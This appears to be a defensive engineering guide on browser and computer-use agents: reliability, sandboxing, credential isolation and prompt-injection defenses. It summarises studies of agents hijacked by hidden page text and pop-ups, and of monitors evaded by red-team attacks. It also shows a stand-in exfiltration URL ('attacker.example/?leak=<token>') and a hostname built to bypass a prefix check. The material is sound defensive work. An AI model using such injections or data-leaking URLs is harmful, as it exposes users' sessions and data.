---
title: "Browser and Computer-Use Agent Reliability and Security in Production"
seoTitle: "Browser & Computer-Use Agent Reliability and Security"
description: "Build reliable, secure browser and computer-use agents: AXTree vs pixel grounding, action caching, session vaults, injection defenses, and postconditions."
author: "Imtiaz Rayhan"
date: "2026-12-06"
updated: "2026-12-31"
reviewed: "2026-12-31"
color: "green"
depth: cornerstone
topics: ["ai-agents-systems", "ai-safety-security", "multimodal-ai"]
audience: ["ai-engineers", "developers", "security"]
tags: ["computer-use", "browser-agents", "playwright", "prompt-injection", "sandboxing", "reliability"]
keywords: ["browser agent reliability production", "computer use agent security", "accessibility tree vs pixel grounding", "browser prompt injection defense", "stagehand action caching", "computer use resolution scaling"]
summary: "Browser and computer-use agents now beat the 72.36% OSWorld-Verified human baseline—and OpenAI Skydive cut desktop latency 17x–26x—yet still fail 10%–20% of workflows and miss 26% of dense icons. Production reliability requires hybrid AXTree/cached grounding, patched container sandboxes, credential vaults, visual injection containment, and postconditions."
keyTakeaways:
  - "Benchmark crossovers do not equal production reliability: frontier systems reach 83%–90% on OSWorld-Verified (above the 72.36% human baseline), but still fail 10%–20% of multi-app workflows, miss 26.0% of dense icons on ScreenSpot-Pro (74.0% icon vs 92.9% text), and face exponential compounding (0.90^10 = 34.9%) without step verification."
  - "Default to the most deterministic grounding layer that fits the page: direct APIs first, hybrid API-to-browser readers (Exa Agent Browse) and cached Playwright/CDP selectors second (Stagehand v4), accessibility-tree refs third (Anthropic browser_toolset_20260801, OpenAI BrowserToolset, Playwright MCP), and pixel/video desktop loops only for canvas, legacy, or native GUIs."
  - "By late December 2026, computer-use APIs are GA across Anthropic (computer_toolset_20260801 & browser_toolset_20260801 on Claude 5.6/5.5), OpenAI (Responses type: computer on GPT-6.3 Astra plus live-video macOS Skydive), and Google (Gemini 4/Helium Interactions computer_use plus VM-isolated proactive Gemini Agent)—with strict viewport, scaling, and batch-halt rules."
  - "Convenience flags and denylists are NOT security boundaries: Playwright MCP --allowed-origins, Browser-Use allowed_domains, OpenAI urlPolicy, and Node.js vm can be bypassed, and Skyvern's Dec 29, 2026 CVE-2026-162059 (CVSS 8.1–8.6, fixed in 1.0.60) allowed host file read/write via an incomplete script denylist. Enforce container/VM sandboxes and network egress allowlists."
  - "Probabilistic classifiers cannot replace containment: WASP measured up to 85.7% intermediate prompt-injection compliance, adversarial pop-ups fooled VLM agents 86% of the time, and METR's Dec 22, 2026 assessment saw 85% of attacks evade blocking monitors—while DeepMind's hybrid deterministic-plus-LLM oversight cut attacks 4x."
  - "Never trust an agent's final summary: assert authoritative DOM, HTTP 2xx, or backend database postconditions after execution, detect thrashing loops via state/screenshot hashing, and manage screenshot history via cache-safe batch pruning or compaction rather than 1-by-1 eviction."
howtoSteps:
  - name: "Choose the lowest-privilege grounding layer on the automation pyramid"
    text: "Exhaust typed APIs, deterministic Playwright/CDP scripts, and cached AXTree action graphs before enabling sandboxed REPL execution or pure-pixel desktop computer use."
  - name: "Normalize viewports, DPI scaling, and batch-halt contracts"
    text: "Enforce exact per-vendor screenshot limits (such as 1080p / 2,576 px max edge on Claude 5.x, detail: original on OpenAI, or 0–1000 denormalization on Gemini), handle macOS 2x Retina DPR, and halt action batches on the first failed step."
  - name: "Isolate browser execution and keep credentials out of LLM context"
    text: "Run browsers inside non-root, capability-dropped containers or cloud microVMs with network-layer egress allowlists, per-site encrypted session contexts, and out-of-band human sign-in or non-cached placeholder variables."
  - name: "Contain DOM and visual prompt injections with TOCTOU-safe approvals"
    text: "Feed rendered accessibility trees rather than raw DOM, enable vendor prompt-injection detectors where available, isolate upload grants from download folders, and re-bind target controls after human confirmation before irreversible writes."
  - name: "Verify deterministic postconditions and prune screenshot history safely"
    text: "Assert real DOM, network, or backend state after every critical workflow, break click-thrashing loops automatically, and compact or batch-prune screenshots without invalidating prompt caches or preserved thinking blocks."
faq:
  - q: "Why do browser agents that score 80%+ on OSWorld-Verified still fail in production?"
    a: "An 85% benchmark score still means roughly 1 in 7 tasks fails, and cross-app and browser subsets trail overall averages (for example, claude-fable-5 scored 85.96% overall vs 79.3% on multi_apps and 78.1% on chrome). Live production sites also introduce CAPTCHAs, dynamic A/B DOM changes, slow cold-start dialogs, and dense unlabeled icons where even the top ScreenSpot-Pro cascade misses 26.0% of icons."
  - q: "Should I build on Accessibility Trees (ARIA snapshots) or pure screenshots?"
    a: "Use a hybrid hierarchy. Accessibility trees and ARIA snapshots (Playwright MCP, Anthropic browser_toolset_20260801, OpenAI BrowserToolset, Stagehand v4) provide deterministic element refs that survive layout shifts and cost far fewer tokens than screenshots. Fall back to pure pixels plus region zoom strictly for canvas, WebGL, native desktop apps, or unsemantic legacy portals where ARIA metadata is missing."
  - q: "Are Playwright MCP --allowed-origins or Browser-Use allowed_domains enough to stop data exfiltration?"
    a: "No. Both Microsoft (Playwright MCP) and Browser-Use—as well as OpenAI's urlPolicy docs—explicitly state that browser-side URL guards are conveniences for aligned models, not security boundaries. Redirects, pop-ups, embedded subresources, and page scripts can bypass them. Always enforce an egress allowlist at the container, VM, or proxy network layer blocking loopback, RFC 1918, and 169.254.169.254 metadata ranges."
  - q: "How do I log a browser agent into authenticated SaaS apps without leaking passwords to the LLM?"
    a: "Prefer out-of-band human authentication (such as OpenAI Agents API browser_authentication forms or Browserbase Live View into an encrypted Context) using a dedicated low-privilege service account. If you inject credentials via local placeholder variables like Stagehand variables, explicitly set cache: false on credentialed calls so values are not sent to server-side action caches, and disable console/network diagnostic reads unless scrubbed."
  - q: "Why do pixel clicks drift off-target on high-DPI or Retina screens?"
    a: "Coordinate drift occurs when the captured screenshot resolution differs from the logical coordinate space accepted by the OS or browser, or when an API downscales an oversized image. On macOS Retina (2x DPR), either downscale captures 2x before sending or halve returned coordinates before clicking. On Anthropic computer_toolset_20260801, keep images within 2,576 px max edge and 4,784 visual tokens (and avoid >20 images per request); on OpenAI, send detail: original and map scaled images back cleanly."
  - q: "Does dropping the oldest screenshot on every turn save tokens safely?"
    a: "No. Evicting one screenshot per turn mutates the prompt prefix on every request, invalidating your prompt cache every single turn—and on Claude 5.x models, client-side history edits also break preserved thinking-block prefix checks. Instead, prune in batches (such as keeping 3 images every 25 turns) on older models, or use server-side compaction (compact_20260112, beta as of December 2026) and durable turn checkpoints."
sources:
  - title: "Computer use tool (Claude API Reference)"
    url: "https://platform.claude.com/docs/en/agents-and-tools/tool-use/computer-use-tool"
    publisher: "Anthropic (Claude Docs)"
  - title: "Browser use tool (Claude API Reference)"
    url: "https://platform.claude.com/docs/en/agents-and-tools/tool-use/browser-use-tool"
    publisher: "Anthropic (Claude Docs)"
  - title: "Best practices for computer and browser use with Claude"
    url: "https://claude.com/resources/articles/best-practices-for-computer-and-browser-use-with-claude"
    publisher: "Anthropic Engineering"
  - title: "Mitigating the risk of prompt injections in browser use"
    url: "https://www.anthropic.com/research/prompt-injection-defenses"
    publisher: "Anthropic Alignment"
  - title: "Computer use (OpenAI Responses API)"
    url: "https://developers.openai.com/api/docs/guides/tools-computer-use"
    publisher: "OpenAI Developer Docs"
  - title: "Computer use integration guide (Sandboxing & Confirmations)"
    url: "https://developers.openai.com/api/docs/guides/tools-computer-use-integration"
    publisher: "OpenAI Developer Docs"
  - title: "Browser and desktop SDK drivers"
    url: "https://developers.openai.com/api/docs/guides/tools-computer-use-sdk-drivers"
    publisher: "OpenAI Developer Docs"
  - title: "Computer use (OpenAI Agents API hosted browser)"
    url: "https://developers.openai.com/api/docs/guides/agents-api/tools/computer-use"
    publisher: "OpenAI Developer Docs"
  - title: "Computer Use (Gemini Interactions API)"
    url: "https://aistudio.google.com/docs/computer-use"
    publisher: "Google AI Studio"
  - title: "Playwright MCP Server"
    url: "https://github.com/microsoft/playwright-mcp"
    publisher: "Microsoft"
  - title: "Stagehand v4 Caching Best Practices"
    url: "https://docs.stagehand.dev/v4/best-practices/caching"
    publisher: "Browserbase / Stagehand"
  - title: "Browserbase Contexts (Persistent Authenticated Sessions)"
    url: "https://docs.browserbase.com/platform/browser/core-features/contexts"
    publisher: "Browserbase"
  - title: "OSWorld: Benchmarking Multimodal Agents for Open-Ended Tasks in Real Computer Environments (arXiv:2404.07972)"
    url: "https://arxiv.org/abs/2404.07972"
    publisher: "arXiv"
  - title: "OSWorld-Verified: Fixing 300+ Issues in Desktop Agent Evaluation"
    url: "https://xlang.ai/blog/osworld-verified"
    publisher: "XLANG Lab"
  - title: "ScreenSpot-Pro: GUI Grounding for Professional High-Resolution Computer Use (arXiv:2504.07981)"
    url: "https://arxiv.org/abs/2504.07981"
    publisher: "arXiv"
  - title: "WASP: Benchmarking Web Agent Security Against Prompt Injection Attacks (arXiv:2504.18575)"
    url: "https://arxiv.org/abs/2504.18575"
    publisher: "arXiv (Meta AI)"
related: ["guide:how-computer-use-agents-work", "guide:browser-agents-compared-2026", "guide:camel-dual-llm-prompt-injection-defense", "guide:sandboxing-ai-generated-code", "guide:prompt-caching-kv-cache-agent-loops", "glossary:computer-use", "glossary:agentic-browser", "glossary:prompt-injection", "skill:human-in-the-loop-gate", "tool:playwright-mcp", "tool:stagehand", "tool:browser-use", "tool:browserbase", "tool:skyvern"]
---

Demos of [computer-use](/glossary/computer-use) and [agentic browser](/glossary/agentic-browser) workflows look effortless on a clean local tab. Production breaks them in four predictable ways: multi-step click errors compound exponentially, minor viewport or DPI mismatches shift pixel targets off buttons, dynamic pop-ups and hidden DOM strings hijack the agent's next action, and saved cookies turn a single prompt injection into full account takeover.

If you already know [how computer-use agents work](/guides/concepts/how-computer-use-agents-work) and have compared [the main browser-agent frameworks](/guides/comparisons/browser-agents-compared-2026), this guide covers the harder engineering layer: choosing the right grounding architecture, wiring December 2026 GA APIs cleanly, isolating sessions and credentials, defending against DOM and visual [prompt injection](/glossary/prompt-injection), and enforcing deterministic postconditions so workflows stop failing silently.

## The production reliability reality: benchmarks vs. compounding error

Agent capability climbed rapidly between 2024 and December 2026, but the gap between leaderboard averages and unattended production reliability remains wide:

| Benchmark | Verified scope | Human baseline | 2025–2026 verified results | Production failure takeaway |
| --- | --- | ---: | --- | --- |
| **OSWorld / OSWorld-Verified** ([`arXiv:2404.07972`](https://arxiv.org/abs/2404.07972); [XLANG Lab](https://xlang.ai/blog/osworld-verified)) | `369` original desktop/web tasks (`356–361` valid after ~300 fixes), `134` execution evaluators | `72.36%` | `claude-opus-5[1m]` `83.39%`, `claude-fable-5[1m]` `85.96%` (pure models); `Intelligence-Indeed Agent` `90.19%` (with coding actions) | Still `10%–20%` task failures; `claude-fable-5` drops from `85.96%` overall to `79.3%` on `multi_apps` and `78.1%` on `chrome`. |
| **Online-Mind2Web** (`arXiv:2504.01382`) | `300` live tasks across `136` real websites (`83` easy, `143` medium, `74` hard) | Human-evaluated trajectories | Early human-evaluated baselines hit `28%–30.7%` (`Agent-E`, `Browser Use`, `SeeAct`) up to `56.3%` (`Claude CU 3.7`) and `61.3%` (`OpenAI Operator`) | Live websites introduce bot walls, CAPTCHAs, layout A/B tests, and multi-constraint numeric/date filters absent from static clones. |
| **WorkArena++** (`arXiv:2407.05291`) | `682` compositional ServiceNow enterprise tasks (vs. `33` L1 tasks in WorkArena) | `93.9% ± 3.4%` | Early frontier models scored `0.0%` on L3 compositional planning | Enterprise workflows demand implicit policy compliance, retrieval, and arithmetic—GUI clicking alone is insufficient. |
| **ScreenSpot-Pro** ([`arXiv:2504.07981`](https://arxiv.org/abs/2504.07981)) | `1,581` high-res professional GUI targets across `23` desktop apps | Expert human annotations | Top 2025–2026 cascade (`GAMA-Cascade`) hits `85.71%` overall: **`92.9%` text vs. `74.0%` icons** (`Indeed-UI-32B-zoomin` `82.73%`) | **The Icon-vs-Text Chasm:** even the #1 multi-model cascade misses **`26.0%`** of dense professional icons without semantic refs or region zoom. |

Simple compounding math explains why unverified pixel loops collapse on multi-page enterprise flows. If each UI action succeeds with probability `p` in an open loop over `N` steps:

```text
p = 0.95 (strong text target):  10 steps = 59.9%   |  20 steps = 35.8%
p = 0.90 (typical web step):    10 steps = 34.9%   |  20 steps = 12.2%
p = 0.74 (dense icon target):   10 steps =  4.9%   |  20 steps =  0.2%
```

That is why top OSWorld-Verified systems pair GUI vision with **deterministic code actions**, why [XLANG Lab's OSWorld-Verified postmortem](https://xlang.ai/blog/osworld-verified) found initialization timing races (apps taking up to a minute to launch on cold volumes while keystrokes fired blindly), and why [Anthropic's computer-use docs](https://platform.claude.com/docs/en/agents-and-tools/tool-use/computer-use-tool) explicitly warn: *"Claude sometimes acts as if its actions succeeded without explicitly checking their results."*

## Grounding architectures and the production automation pyramid

Treat pure-pixel computer use as the **last resort**, not the starting point. Escalate down this five-tier automation pyramid only when the cheaper, more deterministic tier cannot see or operate the target:

1. **Direct API or typed MCP tool:** Zero visual grounding error, minimal prompt-injection surface, deterministic error codes.
2. **Deterministic Playwright/CDP script or cached action replay:** Zero LLM inference on steady-state screens, millisecond execution, full Git diff auditability.
3. **Accessibility-tree (AXTree) / ARIA-snapshot browser agent:** Structured semantic refs (`ref_2`, `ref=e10`) that survive responsive layout shifts at a fraction of screenshot token cost.
4. **Sandboxed code-execution hybrid (`exec_js` / REPL over CDP):** Collapses pagination, filtering, and retries into a single turn—strictly inside a hardened container or VM.
5. **Pure-pixel computer use + region `zoom`:** Required only for `<canvas>`, WebGL, cross-origin iframes lacking ARIA semantics, legacy portals, or native desktop apps.

| Grounding architecture | 2026 implementations | Core advantage | Primary blind spots & caveats |
| --- | --- | --- | --- |
| **AXTree / ARIA snapshots** | [Playwright MCP](https://github.com/microsoft/playwright-mcp) (default), [Anthropic `browser_toolset_20260801`](https://platform.claude.com/docs/en/agents-and-tools/tool-use/browser-use-tool), [OpenAI `BrowserToolset`](https://developers.openai.com/api/docs/guides/tools-computer-use-sdk-drivers) | Deterministic semantic refs; resilient to CSS/layout reflow; lower token cost than screenshots | Blind to `<canvas>`, WebGL, unlabeled icon `<div>` controls, and OS-native `<select>` / file dialogs rendered outside the viewport. |
| **Hybrid AXTree + Vision + Action Caching** | [Stagehand v4](https://docs.stagehand.dev/v4/best-practices/caching) (direct CDP, merges iframes & shadow DOM), [Skyvern](/tools/skyvern) (`>=1.0.60` after Dec 29, 2026 `CVE-2026-162059`), [Exa Agent Browse](/tools/exa) (API-to-browser escalation), Playwright MCP (`--caps=vision` + `--snapshot-boxes`) | Replays cached XPath/selectors with zero LLM calls when UI is stable; self-heals on DOM drift | Cached `act()` runs without self-healing until fallback; locator-scoped calls bypass Stagehand's server cache (`DISABLED`); **must disable cache on credentialed steps**. |
| **Code-Execution / Persistent REPL over CDP** | [OpenAI `exec_js`/`exec_py`](https://developers.openai.com/api/docs/guides/tools-computer-use) (recommended for `gpt-6.3-astra`), [Browser-Use 1.0](/tools/browser-use) (Python REPL + raw CDP) | Eliminates 10+ round trips on tables, loops, and conditional checks | **Severe RCE / exfiltration risk** if run outside a container/VM; Node.js `vm`, restricted Python globals, and AST denylists (`CVE-2026-162059`) are explicitly *not* security boundaries. |
| **Pure-Pixel & Live-Video Computer Use (+ `zoom`)** | [Anthropic `computer_toolset_20260801`](https://platform.claude.com/docs/en/agents-and-tools/tool-use/computer-use-tool), [OpenAI `type: "computer"`](https://developers.openai.com/api/docs/guides/tools-computer-use-integration) & [Skydive](/news/2026-12-15-openai-skydive-realtime-macos-computer-use) live-video macOS CUA, [Gemini `computer_use`](https://aistudio.google.com/docs/computer-use) | Works on any pixels (Citrix, native apps, canvas, legacy ERP); live video streams like Skydive cut action latency 17x–26x | `~1,000–1,800` tokens per screenshot on Claude; high sensitivity to DPI/scaling bugs; weak dense-icon grounding without `zoom` or keyboard shortcuts; open full-duplex models like [MiniCPM-o 5.5](/news/2026-12-31-openbmb-minicpm-o-5-5-open-weights-full-duplex) still delegate end-to-end CUA to background agents. |

*(Note: Set-of-Mark bounding-box overlays [`arXiv:2310.11441`] bridged earlier VLMs, but clutter dense interfaces and are largely superseded by native 2026 coordinate models + `zoom` + AXTree refs. Likewise, [Anthropic's May 2026 engineering benchmarks](https://claude.com/resources/articles/best-practices-for-computer-and-browser-use-with-claude) found that coordinate-grid overlays, quadrant tiling, and resize-filter tweaks like Lanczos vs. `sips` produced **no consistent click-accuracy gain**.)*

## December 2026 GA APIs, viewport scaling, and batch-halt contracts

By late December 2026, all three frontier labs have graduated computer use out of early single-action previews—and older 2025 wrappers now break with HTTP 400 errors or silent click offsets:

- **Anthropic (GA, no beta header):** Claude 5.x models (`claude-opus-5-6`, `claude-sonnet-5-6`, `claude-opus-5-5`, `claude-sonnet-5-5`, `claude-haiku-5-5`, `claude-fable-5-2`, `claude-mythos-5-2`, plus `claude-opus-4-8`) use **`computer_toolset_20260801`** (17 desktop tools, ~4,520–4,590 schema tokens) and **`browser_toolset_20260801`** (27 default browser tools with dual `RefTarget` + `CoordinateTarget`, plus 4 disabled-by-default high-risk members: `javascript_exec`, `file_upload`, `read_console`, `read_network`). On the Claude API, passing legacy `computer_20251124` (beta for 4.x models as of December 2026) to Claude 5.x returns HTTP `400`, and December 21's **Claude Opus 5.6 and Sonnet 5.6** lock thinking permanently on (control cost via `output_config.effort`). Every `tool_use` and `tool_result` must carry `"toolset_name": "computer"` (or `"browser"`). On multi-action turns, execute blocks sequentially, **stop on the first failure**, and reply to every unexecuted block with `is_error: true` and `"Not executed: an earlier computer action in this turn failed."`
- **OpenAI (GA Responses API; Agents API hosted browser in beta; Skydive desktop live-video):** Responses API `tools: [{ type: "computer" }]` replaces legacy `computer_use_preview` with batched `actions[]` and `computer_call_output` screenshots at `detail: "original"`. For `gpt-6.3-astra` (launched Dec 11, 2026 with native audio/video and 25% faster serving), OpenAI recommends sandboxed **`exec_js`** (Playwright) or **`exec_py`** (PyAutoGUI) returning `input_image` (`detail: "original"`). On macOS desktop, December 15's [OpenAI Skydive](/news/2026-12-15-openai-skydive-realtime-macos-computer-use) demonstrated streaming live video into GPT-6.1 Terra to cut OSWorld 2.1 task times from ~11 minutes to ~2 minutes behind a two-tier synchronous safety monitor. OpenAI's SDK drivers (`ComputerToolset`, `BrowserToolset`, `ResponsesToolRunner`) default to `maxSteps: 20` and leave `run_script`, `upload_file`, `download_file`, and `read_diagnostics` opt-in.
- **Google Gemini (GA on Gemini 4 / `gemini-helium` / `3.8-flash` / `3.5-flash-lite`; `gemini-3-flash-preview` in preview):** Interactions API `tools: [{"type": "computer_use", "environment": "browser" | "mobile" | "desktop", "enable_prompt_injection_detection": True}]` returns an auditable `intent` string per action and normalized **`0–1000`** coordinates (`int(x / 1000 * width)`), while Google's consumer [proactive Gemini Agent](/news/2026-12-15-google-gemini-agent-and-gemini-4-live) isolates browser runs inside dedicated cloud VMs. Note that `enable_prompt_injection_detection` defaults to **`false`**—you must opt in explicitly.

### Viewport, patch-limit, and DPI coordinate rules

| Vendor / model tier | Recommended viewport | Hard image limits | Coordinate mapping rule |
| --- | --- | --- | --- |
| **Anthropic `computer_toolset_20260801`** (Claude 5.x, Opus 4.8) & Opus 4.7 (`computer_20251124`, beta as of December 2026) | `1920×1080` (avoid unscaled 4K) | Max `2,576 px` long edge; max `4,784` visual tokens (`ceil(w/28) * ceil(h/28)` ≈ `3.75 MP`). **Rejects oversized images** (and tightens per-side limits once `>20` images appear in one request). | Coordinates stay in full-display sent-image pixels—even after `zoom`. |
| **Anthropic Claude 4.6** (`computer_20251124`, beta as of December 2026) | `1280×720` or `1366×768` | Max `1,568 px` long edge; max `1.15 MP`. Silently downscales oversized screenshots → click drift if unscaled. | Pre-scale image and set `display_width_px`/`display_height_px` to resized dims; divide clicks by `scale`. |
| **OpenAI Responses `type: "computer"` / `exec_js`** | `1440×900` (or `1600×900`) | Always send `detail: "original"`; inputs exceeding `30,000` patches after resize are rejected. | Remap scaled coordinates back to CSS/logical pixels; `BrowserToolset` pointer calls always use full visible CSS pixels. |
| **Google Gemini `computer_use`** | `1440×900` | No display size parameter required. | Denormalize `0–1000` coords to active viewport `(width, height)`. |

On **macOS Retina (`DPR = 2`)**, screenshots capture at 2× logical screen pixels—always normalize capture scaling and remap coordinates through one tested utility rather than ad-hoc arithmetic:

```python
import math
from dataclasses import dataclass

@dataclass(frozen=True)
class ViewportScaler:
    logical_width: int
    logical_height: int
    capture_width: int
    capture_height: int
    max_long_edge: int = 2576
    max_visual_tokens: int = 4784
    patch_px: int = 28

    def __post_init__(self) -> None:
        if min(self.logical_width, self.logical_height, self.capture_width, self.capture_height) <= 0:
            raise ValueError("logical and capture dimensions must be positive")
        if self.max_long_edge <= 0 or self.max_visual_tokens < 1 or self.patch_px <= 0:
            raise ValueError("max_long_edge, max_visual_tokens, and patch_px must be >= 1")

    def target_send_size(self) -> tuple[int, int]:
        """Compute aspect-preserving (w, h) guaranteed within API edge & patch caps."""
        w, h = self.capture_width, self.capture_height
        scale = min(1.0, self.max_long_edge / max(w, h))
        sw, sh = max(1, int(w * scale)), max(1, int(h * scale))
        # Shrink slightly if discrete patch ceiling exceeds token budget
        while math.ceil(sw / self.patch_px) * math.ceil(sh / self.patch_px) > self.max_visual_tokens:
            scale *= 0.98
            sw, sh = max(1, int(w * scale)), max(1, int(h * scale))
        return sw, sh

    def to_logical_xy(
        self,
        model_x: float,
        model_y: float,
        normalized_1000: bool = False,
    ) -> tuple[int, int]:
        """Map model coordinates (sent-image px or Gemini 0-1000) to logical OS/CSS px."""
        if not (math.isfinite(model_x) and math.isfinite(model_y)):
            raise ValueError("coordinates must be finite")
        if normalized_1000:
            if not (0.0 <= model_x <= 1000.0 and 0.0 <= model_y <= 1000.0):
                raise ValueError(f"normalized coordinates out of [0, 1000]: ({model_x}, {model_y})")
            lx = int((model_x / 1000.0) * self.logical_width)
            ly = int((model_y / 1000.0) * self.logical_height)
        else:
            send_w, send_h = self.target_send_size()
            if not (0.0 <= model_x <= send_w and 0.0 <= model_y <= send_h):
                raise ValueError(f"pixel coordinates out of [0, {send_w}]x[0, {send_h}]")
            lx = round(model_x * (self.logical_width / send_w))
            ly = round(model_y * (self.logical_height / send_h))
        return (
            min(self.logical_width - 1, lx),
            min(self.logical_height - 1, ly),
        )
```

## Session isolation, credential vaults, and container egress sandboxing

An authenticated browser session holds live bearer cookies, CSRF tokens, and SSO grants. Treat every agent browser as an untrusted execution environment (extending our [code-sandboxing architecture](/guides/advanced/sandboxing-ai-generated-code)):

### 1. Keep raw credentials out of prompts, caches, and diagnostics
- **Use out-of-band human login first:** Prefer a dedicated low-privilege service account authenticated outside the LLM context—via [OpenAI Agents API `browser_authentication`](https://developers.openai.com/api/docs/guides/agents-api/tools/computer-use) (in beta as of December 2026, which omits submitted credentials from chat history) or [Browserbase](/tools/browserbase) Live View into an encrypted Context.
- **Isolate persistent contexts cleanly:** [Browserbase Contexts](https://docs.browserbase.com/platform/browser/core-features/contexts) encrypt Chromium user-data directories at rest (cookies, `localStorage`, `IndexedDB`, Service Workers), but **do not persist `sessionStorage` or HTTP cache** (stash `sessionStorage` into `localStorage` before close if required). Maintain **one Context per site per login**, never run concurrent sessions against the same Context (avoiding token races and server logouts), and set `persist: false` on read-only runs so a hijacked session cannot poison saved auth state. On [Playwright MCP](/tools/playwright-mcp), default to `--isolated` + read-only `--storage-state`.
- **Disable action caching on credentialed steps:** [Stagehand v4](/tools/stagehand) `variables` (`%password%`) stay out of LLM provider requests, **except** when Browserbase server-side caching is enabled—[Stagehand's docs](https://docs.stagehand.dev/v4/best-practices/caching) explicitly require `cache: false` on any call carrying credentials.
- **Scrub diagnostics and avoid exposed local CDP ports:** Keep `read_console` / `read_network` / `read_diagnostics` disabled unless stripped of cookies, headers, and query tokens. Never bind an unauthenticated Chromium CDP port on a shared host (`127.0.0.1` lets any local process hijack logged-in cookies).

### 2. Enforce real OS/VM sandboxes and network-layer egress allowlists
Every major browser-agent vendor explicitly warns that **application-layer URL lists and redaction flags are NOT security boundaries**: [Playwright MCP](https://github.com/microsoft/playwright-mcp) notes `--allowed-origins`, `--secrets`, and `--redact-url-params` do not block redirects or serve as a security boundary; [OpenAI's SDK driver docs](https://developers.openai.com/api/docs/guides/tools-computer-use-sdk-drivers) warn `urlPolicy` cannot restrict redirects, pop-ups, page scripts, or subresources; and [OpenAI's integration guide](https://developers.openai.com/api/docs/guides/tools-computer-use-integration) stresses that Node.js `vm` and restricted Python globals are **not** security boundaries.

Run browser containers as a non-root user with dropped Linux capabilities, no `--no-sandbox` shortcuts on Chromium, and a dedicated egress proxy (or `--network none` for offline/replay runs) that enforces domain allowlists and blocks `127.0.0.0/8`, `169.254.0.0/16` (cloud metadata), and RFC 1918 private networks:

```bash
# Hardened container baseline (adapted from OpenAI Computer Use integration guide)
# Pair with an allowlisting egress proxy instead of --network none when live web access is required.
# Note: running Chromium without --no-sandbox under --cap-drop ALL requires a seccomp profile
# permitting user namespaces (clone CLONE_NEWUSER), e.g., Playwright's container seccomp profile.
docker run --rm -d --name browser-agent-sandbox \
  --network none \
  --read-only -e HOME=/tmp --tmpfs /tmp:rw,nosuid,size=256m \
  --cap-drop ALL --security-opt no-new-privileges \
  --pids-limit 256 --memory 2g --cpus 2 --shm-size 512m \
  --user 10001:10001 \
  browser-agent-image
```

When validating navigation URLs in host code *in addition* to network egress filtering, parse with `urllib.parse.urlparse`, allow only `https` (or explicit loopback dev hosts), reject non-HTTP schemes (`javascript:`, `file:`, `data:`, `chrome:`), compare exact `(scheme, hostname, port)`—never string prefixes (`https://example.com.evil.test` bypasses `startswith("https://example.com")`)—and re-check after every redirect.

## Defending against DOM and visual indirect prompt injection

Web pages are hostile untrusted inputs. Published empirical benchmarks prove that system prompts and reasoning models alone cannot contain browser prompt injection:

- **WASP ([`arXiv:2504.18575`](https://arxiv.org/abs/2504.18575), Meta AI):** Across live VisualWebArena attacks, `OpenAI o1` (AXTree + system hierarchy) began obeying webpage injections in **`85.7%`** of task-related trials (`16.7%` end-to-end attack success), and `Claude Sonnet 3.7` Extended Thinking hit **`53.6%`** intermediate ASR (`50.0%` even with defensive system prompts). The authors call low end-to-end completion **"security by incompetence"**—as 2026 agents cross `80%–90%` capability, attackers gain reliable multi-step execution.
- **Adversarial Pop-ups (`arXiv:2411.02391`, ACL 2025):** Visual pop-ups injected on OSWorld and VisualWebArena achieved an **`86%`** average click-hijack rate and cut task success by **`47%`**.
- **OS-Harm (`arXiv:2506.14866`, NeurIPS 2025 Spotlight):** Across 150 OSWorld safety tasks, static prompt injections achieved `10%` unsafe compliance on Claude 3.7 Sonnet and `20%` on `o4-mini`, alongside `4%–8%` spontaneous model misbehavior.
- **Anthropic's honest baseline & late-2026 monitor audits ([`anthropic.com/research/prompt-injection-defenses`](https://www.anthropic.com/research/prompt-injection-defenses)):** Even after layered training and classifier defenses against adaptive Best-of-N attacks, Anthropic warns: *"A 1% attack success rate—while a significant improvement—still represents meaningful risk. No browser agent is immune to prompt injection."* December 2026 audits reinforced the same rule: [METR's assessment of Anthropic's internal agent monitors](/news/2026-12-23-metr-anthropic-agent-control-alignment-assessment) found `85%` of `861` red-team attacks bypassed blocking classifiers, whereas Google DeepMind's [hybrid Security Oversight Agent](https://deepmind.google/blog/bringing-real-time-security-oversight-to-ai-agents/) cut attacks `4×` by pairing deterministic provenance rules with selective LLM checks. And self-hosted browser frameworks carry classic server-side security risk too—such as Skyvern's December 29, 2026 **`CVE-2026-162059`** (`CVSS 8.1–8.6`, fixed in `1.0.60`), where an incomplete script denylist in `is_safe_script_code()` allowed arbitrary host file reads and writes.

Build five structural controls (aligned with [OWASP Agentic Top 10](/guides/ai-safety/owasp-agentic-top-10) `ASI01`–`ASI03`, `ASI05`–`ASI06`, `ASI08`–`ASI09` and architectural isolation patterns in [our CaMeL dual-LLM defense guide](/guides/ai-safety/camel-dual-llm-prompt-injection-defense)):

1. **Read rendered semantics, not raw HTML:** Build page reads from rendered accessibility trees or visible text rather than raw DOM source so `display: none`, zero-opacity CSS, HTML comments, and hidden metadata never enter context.
2. **Use official vendor toolsets and detectors:** Anthropic's parallel tool-return prompt-injection classifiers run automatically only on official `computer_toolset_20260801` / `browser_toolset_20260801` / `computer_20251124` tools (**not** custom developer screenshot tools). On Gemini `computer_use`, explicitly set `enable_prompt_injection_detection: True`. Keep all untrusted page content strictly inside JSON-encoded `tool_result` blocks—never inject developer instructions inside `tool_result`.
3. **Separate upload grants from browser downloads:** Never point `file_upload` at the browser's download folder (or any website can trigger a download and trick the agent into uploading it elsewhere). Issue single-use, caller-approved `grant_id` tokens (as in [OpenAI's SDK drivers](https://developers.openai.com/api/docs/guides/tools-computer-use-sdk-drivers)) rather than letting the model pass filesystem paths.
4. **Enforce a 3-tier human confirmation gate (with TOCTOU protection):** Implement [human-in-the-loop gates](/skills/workflow/human-in-the-loop-gate) in application code before executing *each* action in a batch—never relying on system prompts:
   - *User takeover required:* final step of password changes, bypassing HTTPS/malware warnings or paywalls.
   - *Always confirm at action time:* deleting records, changing permissions/API keys, solving CAPTCHAs, running downloaded files/extensions, submitting forms or messages to third parties, confirming financial transactions, or navigating to URLs carrying sensitive data.
   - *TOCTOU re-binding:* While a human reads a confirmation modal, a hostile page can navigate or swap the element under `(x, y)` or keyboard focus. Re-verify URL origin, element ref, and control label immediately before executing the approved action, and disallow unbound `key` / null-target `type` actions in confirmation flows.
5. **Treat data-carrying URLs as exfiltration:** Block navigation to non-allowlisted origins even on `GET` requests, because an injected link like `https://attacker.example/?leak=<token>` exfiltrates session data without a single `POST` form.

## Deterministic postconditions, loop breakers, and cache-safe history

Close the reliability loop with three host-side invariants that keep long browser trajectories bounded, verifiable, and affordable:

### 1. Deterministic postcondition checks and thrashing breakers
